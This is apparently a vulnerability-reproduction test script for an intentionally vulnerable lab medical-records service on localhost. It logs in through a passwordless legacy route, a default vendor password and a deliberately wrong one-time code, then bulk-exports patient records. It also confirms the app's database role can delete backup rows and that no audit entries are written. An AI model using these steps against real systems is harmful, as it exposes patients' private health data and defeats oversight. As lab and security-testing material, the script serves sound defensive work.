#!/usr/bin/env bash
# main（脆弱構成）で4層の穴を再現する。どれか1つでも再現できなければ非0で終わる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-24900}"
DIRECT_PORT="${LAB_DIRECT_PORT:-24901}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-remote-ehr-lab" and d.get("patients_seeded")==5 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-remote-ehr-lab did not become ready on ${BASE_URL}" >&2
  exit 1
fi

pre_logs="$(docker compose exec -T db psql -U postgres -d lab_ehr -t -A -c "SELECT count(*) FROM access_audit_logs;")"
if ! [[ "$pre_logs" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read access_audit_logs count (got '${pre_logs}')" >&2
  exit 1
fi

echo "=== [1] Remote entry: legacy route without password, dormant vendor account, and MFA not enforced ==="
wrong_otp="$(python3 - <<'PY'
import base64, hashlib, hmac, struct, time
secret = "JBSWY3DPEHPK3PXP"
def code(t):
    key = base64.b32decode(secret + "=" * (-len(secret) % 8))
    mac = hmac.new(key, struct.pack(">Q", int(t // 30)), hashlib.sha1).digest()
    off = mac[-1] & 0x0F
    return f"{(struct.unpack('>I', mac[off:off + 4])[0] & 0x7FFFFFFF) % 1000000:06d}"
now = time.time()
near = {code(now + d * 30) for d in range(-4, 5)}
cand = int(code(now))
while f"{cand:06d}" in near:
    cand = (cand + 7919) % 1000000
print(f"{cand:06d}")
PY
)"
curl -fsS -m 5 -H 'Content-Type: application/json' \
  -d '{"username":"ehr_admin"}' "${BASE_URL}/remote/legacy/session" > "$TMP_DIR/legacy.json"
curl -fsS -m 5 -H 'Content-Type: application/json' \
  -d '{"username":"vendor_maint","password":"demo_vendor_default"}' "${BASE_URL}/remote/login" > "$TMP_DIR/vendor.json"
curl -fsS -m 5 -H 'Content-Type: application/json' \
  -d "{\"username\":\"nurse_remote01\",\"password\":\"Demo-Remote-Pass-01\",\"otp\":\"${wrong_otp}\"}" "${BASE_URL}/remote/login" > "$TMP_DIR/nurse.json"

python3 - "$TMP_DIR/legacy.json" "$TMP_DIR/vendor.json" "$TMP_DIR/nurse.json" <<'PY'
import json, pathlib, sys
legacy, vendor, nurse = (json.loads(pathlib.Path(p).read_text(encoding="utf-8")) for p in sys.argv[1:4])
if not legacy.get("token") or legacy.get("username") != "ehr_admin":
    sys.exit("FAIL: legacy route did not issue a password-less session for ehr_admin")
if not vendor.get("token") or vendor.get("username") != "vendor_maint":
    sys.exit("FAIL: dormant vendor account without MFA could not log in")
if not nurse.get("token"):
    sys.exit("FAIL: login with a wrong one-time code was rejected")
print("REPRODUCED [1]: legacy route issued a session without password; dormant vendor account and wrong OTP were accepted.")
PY
nurse_token="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1]))["token"])' "$TMP_DIR/nurse.json")"

echo "=== [2] Reach: remote session reads internal bulk export (hospital + attached care facility) and direct app port ==="
curl -fsS -m 5 -H "Authorization: Bearer ${nurse_token}" "${BASE_URL}/internal/ehr/export" > "$TMP_DIR/export.json"
curl -fsS -m 5 -H "Authorization: Bearer ${nurse_token}" "${BASE_URL}/internal/carehome/residents" > "$TMP_DIR/carehome.json"
python3 - "$TMP_DIR/export.json" "$TMP_DIR/carehome.json" <<'PY'
import json, pathlib, sys
exp, care = (json.loads(pathlib.Path(p).read_text(encoding="utf-8")) for p in sys.argv[1:3])
items = exp.get("items") or []
if len(items) != 5:
    sys.exit(f"FAIL: expected 5 exported records, got {len(items)}")
if {x.get("facility_code") for x in items} != {"facility_h", "facility_c"}:
    sys.exit("FAIL: export did not span both facilities")
for key in ("full_name", "address", "diagnosis", "phone", "mobile", "email"):
    if any(key not in x for x in items):
        sys.exit(f"FAIL: export missing field {key}")
if [x.get("full_name") for x in care.get("items") or []] != ["佐藤 花子", "渡辺 健太"]:
    sys.exit("FAIL: care facility residents not exposed as expected")
print("REPRODUCED [2]: remote staff session exported 5 records with name/address/diagnosis/phone/mobile/email across both facilities.")
PY
direct_resp="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" || true)"
if ! echo "$direct_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-remote-ehr-lab" else 1)' 2>/dev/null; then
  echo "FAIL: expected direct app port ${DIRECT_PORT} to serve jusnity-remote-ehr-lab" >&2
  exit 1
fi
echo "REPRODUCED [2b]: direct app port ${DIRECT_PORT} bypasses the edge."

echo "=== [3] DB privilege: app role is SUPERUSER and can wipe backup ledger (rolled back) ==="
docker compose exec -T api python3 - <<'PY'
import os, sys, psycopg
with psycopg.connect(os.environ["DATABASE_URL"], autocommit=True) as conn:
    is_super = conn.execute("SELECT usesuper FROM pg_user WHERE usename = current_user").fetchone()[0]
    if is_super is not True:
        sys.exit(f"FAIL: expected app role to be superuser, got {is_super}")
    conn.execute("BEGIN")
    deleted = conn.execute("DELETE FROM lab_backup_snapshots").rowcount
    conn.execute("ROLLBACK")
    if deleted != 3:
        sys.exit(f"FAIL: expected to delete 3 backup rows in rolled-back tx, got {deleted}")
print("REPRODUCED [3]: app DB role is SUPERUSER and could delete all 3 backup ledger rows (rolled back).")
PY

echo "=== [4] Audit trail: no rows recorded for the logins and exports above ==="
post_logs="$(docker compose exec -T db psql -U postgres -d lab_ehr -t -A -c "SELECT count(*) FROM access_audit_logs;")"
if [[ "${post_logs}" != "${pre_logs}" ]]; then
  echo "FAIL: expected 0 new audit rows on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED [4]: new audit rows = 0."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
